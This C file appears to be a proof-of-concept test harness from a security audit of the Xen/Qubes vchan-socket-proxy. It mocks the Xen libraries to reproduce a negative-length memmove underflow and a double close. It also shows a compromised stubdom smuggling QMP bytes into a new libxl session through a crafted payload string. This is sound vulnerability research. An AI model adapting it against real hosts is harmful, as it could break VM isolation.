#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <string.h>
#include <stdbool.h>
#include <errno.h>
#include <unistd.h>
#include <fcntl.h>
#include <sys/socket.h>
#include <sys/select.h>
#include <dlfcn.h>

/* Track close() calls and optionally inject EAGAIN on read() */
static int test_mode = 0;
static int tracked_fd = -1;
static int tracked_close_count = 0;
static int inject_eagain_once = 0;

static ssize_t (*real_read)(int, void *, size_t) = NULL;
static int (*real_close)(int) = NULL;

ssize_t read(int fd, void *buf, size_t count) {
    if (!real_read) real_read = dlsym(RTLD_NEXT, "read");
    if (test_mode == 1 && fd == tracked_fd && inject_eagain_once) {
        inject_eagain_once = 0;
        fprintf(stderr, "  [MOCK] read(fd=%d) injecting -1 with errno=EAGAIN (insiz before read)\n", fd);
        errno = EAGAIN;
        return -1;
    }
    return real_read(fd, buf, count);
}

int close(int fd) {
    if (!real_close) real_close = dlsym(RTLD_NEXT, "close");
    if (fd == tracked_fd && tracked_fd >= 0) {
        tracked_close_count++;
        int rc = real_close(fd);
        fprintf(stderr, "  [MOCK] close(fd=%d) call #%d -> rc=%d errno=%d (%s)\n",
                fd, tracked_close_count, rc, errno, rc < 0 ? strerror(errno) : "OK");
        return rc;
    }
    return real_close(fd);
}

#define main proxy_orig_main
#include "proxy_src/vchan-socket-proxy.c"
#undef main

/* Mock Xen/vchan backend backed by real io.c ring logic */
static struct vchan_interface mock_ring_page;
static uint8_t mock_ring_storage[4096];
static int mock_evt_pipe[2] = {-1, -1};
static int dummy_evt = 1, dummy_gnttab = 1;

xenevtchn_handle *xenevtchn_open(struct xentoollog_logger *l, unsigned f) { (void)l; (void)f; return (xenevtchn_handle *)&dummy_evt; }
int xenevtchn_close(xenevtchn_handle *h) { (void)h; return 0; }
int xenevtchn_fd(xenevtchn_handle *h) { (void)h; return mock_evt_pipe[0]; }
int xenevtchn_notify(xenevtchn_handle *h, evtchn_port_t p) { (void)h; (void)p; return 0; }
xenevtchn_port_or_error_t xenevtchn_pending(xenevtchn_handle *h) {
    (void)h;
    char b;
    (void)real_read(mock_evt_pipe[0], &b, 1);
    return 1;
}
int xenevtchn_unmask(xenevtchn_handle *h, evtchn_port_t p) { (void)h; (void)p; return 0; }
int xengnttab_close(xengnttab_handle *h) { (void)h; return 0; }
int xengnttab_unmap(xengnttab_handle *h, void *a, uint32_t c) { (void)h; (void)a; (void)c; return 0; }
int xengntshr_close(xengntshr_handle *h) { (void)h; return 0; }
int xengntshr_unshare(xengntshr_handle *h, void *a, uint32_t c) { (void)h; (void)a; (void)c; return 0; }
void close_xs_srv(struct libxenvchan *ctrl) { (void)ctrl; }
struct libxenvchan *libxenvchan_server_init(struct xentoollog_logger *l, int d, const char *p, size_t a, size_t b) { (void)l;(void)d;(void)p;(void)a;(void)b; return NULL; }
struct libxenvchan *libxenvchan_client_init(struct xentoollog_logger *l, int d, const char *p) { (void)l;(void)d;(void)p; return NULL; }
xc_interface *xc_interface_open(struct xentoollog_logger *l, struct xentoollog_logger *dl, unsigned f) { (void)l;(void)dl;(void)f; return NULL; }
int xc_interface_close(xc_interface *x) { (void)x; return 0; }
int xc_domain_getinfo_single(xc_interface *x, uint32_t d, xc_domaininfo_t *i) { (void)x;(void)d;(void)i; return -1; }
struct xs_handle *xs_open(unsigned long f) { (void)f; return NULL; }
void xs_close(struct xs_handle *h) { (void)h; }
bool xs_watch(struct xs_handle *h, const char *p, const char *t) { (void)h;(void)p;(void)t; return false; }
char **xs_read_watch(struct xs_handle *h, unsigned int *n) { (void)h;(void)n; return NULL; }
bool xs_write(struct xs_handle *h, xs_transaction_t t, const char *p, const void *d, unsigned int l) { (void)h;(void)t;(void)p;(void)d;(void)l; return false; }

static struct libxenvchan *make_mock_client_vchan(void) {
    memset(mock_ring_storage, 0, sizeof(mock_ring_storage));
    struct vchan_interface *ri = (struct vchan_interface *)mock_ring_storage;
    ri->left_order = 10;  /* 1024-byte write ring (client->server) */
    ri->right_order = 11; /* 2048-byte read ring (server->client) */
    ri->srv_live = 1;
    ri->cli_live = 1;
    struct libxenvchan *ctrl = calloc(1, sizeof(*ctrl));
    ctrl->gnttab = (xengnttab_handle *)&dummy_gnttab;
    ctrl->ring = ri;
    ctrl->event = (xenevtchn_handle *)&dummy_evt;
    ctrl->event_port = 1;
    ctrl->is_server = 0;
    ctrl->blocking = 0;
    ctrl->write.shr = &ri->left;
    ctrl->write.buffer = mock_ring_storage + 1024;
    ctrl->write.order = 10;
    ctrl->read.shr = &ri->right;
    ctrl->read.buffer = mock_ring_storage + 2048;
    ctrl->read.order = 11;
    return ctrl;
}

static void stubdom_send_to_dom0(struct libxenvchan *ctrl, const void *data, size_t len) {
    uint8_t *ring = ctrl->read.buffer;
    uint32_t sz = 1u << ctrl->read.order;
    const uint8_t *p = data;
    for (size_t i = 0; i < len; i++) {
        ring[ctrl->read.shr->prod & (sz - 1)] = p[i];
        ctrl->read.shr->prod++;
    }
    char wake = 'W';
    ssize_t wr = write(mock_evt_pipe[1], &wake, 1);
    (void)wr;
}

int main(int argc, char **argv) {
    test_mode = (argc > 1) ? atoi(argv[1]) : 1;
    real_read = dlsym(RTLD_NEXT, "read");
    real_close = dlsym(RTLD_NEXT, "close");

    if (pipe(mock_evt_pipe) != 0) abort();
    set_nonblocking(mock_evt_pipe[0], 1);

    if (test_mode == 1) {
        fprintf(stderr, "[M2-04 mode 1] Testing EAGAIN on input_fd -> insiz += -1 -> vchan_wr() memmove underflow\n");
        int sv[2];
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, sv) != 0) abort();
        set_nonblocking(sv[0], 1);
        /* Put 1 byte in sv[1] so select() reports sv[0] readable, then our wrapper injects EAGAIN */
        if (write(sv[1], "X", 1) != 1) abort();
        tracked_fd = sv[0];
        inject_eagain_once = 1;

        struct vchan_proxy_state st = {
            .ctrl = make_mock_client_vchan(),
            .input_fd = sv[0],
            .output_fd = sv[0],
        };
        insiz = 0;
        outsiz = 0;
        reconnect_marker_value = -1;
        data_loop(&st);
        fprintf(stderr, "[M2-04 mode 1] unexpected clean return (insiz=%d)\n", insiz);
    } else if (test_mode == 2) {
        fprintf(stderr, "[M2-04 mode 2] Testing patch 0609 client-mode reconnect_marker=1 from stubdom\n");
        int sv1[2], sv2[2];
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, sv1) != 0) abort();
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, sv2) != 0) abort();
        set_nonblocking(sv1[0], 1);
        set_nonblocking(sv2[0], 1);
        tracked_fd = sv1[0];
        tracked_close_count = 0;

        struct libxenvchan *ctrl1 = make_mock_client_vchan();
        struct vchan_proxy_state st = {
            .ctrl = ctrl1,
            .input_fd = sv1[0],
            .output_fd = sv1[0],
        };
        insiz = 0;
        outsiz = 0;
        reconnect_marker_value = 1; /* --reconnect-marker=1 as passed by Qubes patch 0610 */
        verbose = 1;

        /* Compromised stubdom sends normal prefix + byte 0x01 + smuggled QMP bytes */
        const char payload[] = "GREET\x01{\"return\":{\"smuggled\":true}}\r\n";
        stubdom_send_to_dom0(ctrl1, payload, sizeof(payload) - 1);

        int rc = data_loop(&st);
        fprintf(stderr, "  Session 1 data_loop() returned %d\n", rc);
        fprintf(stderr, "  tracked_close_count on sv1[0] = %d (expected 2 = DOUBLE CLOSE!)\n", tracked_close_count);
        fprintf(stderr, "  Retained global outsiz = %d, outbuf = '%.*s'\n", outsiz, outsiz, outbuf);

        /* Verify Session 2 (new accepted libxl QMP connection sv2[0]) immediately receives smuggled bytes! */
        tracked_fd = -1;
        struct libxenvchan *ctrl2 = make_mock_client_vchan();
        st.ctrl = ctrl2;
        st.input_fd = sv2[0];
        st.output_fd = sv2[0];
        /* Close peer of sv2 after data_loop drains outbuf? Wait: send EOF on sv2[1] after reading!
           Actually send vchan disconnect (srv_live=0) right after waking select so data_loop writes outsiz then breaks! */
        ctrl2->ring->srv_live = 0;
        char wake = 'W';
        ssize_t wr = write(mock_evt_pipe[1], &wake, 1);
        (void)wr;
        data_loop(&st);

        char got[256] = {0};
        ssize_t n = real_read(sv2[1], got, sizeof(got) - 1);
        fprintf(stderr, "  Session 2 (brand new libxl socket sv2) received %zd smuggled bytes: '%s'\n", n, got);
        free(ctrl1);
        free(ctrl2);
    }
    return 0;
}
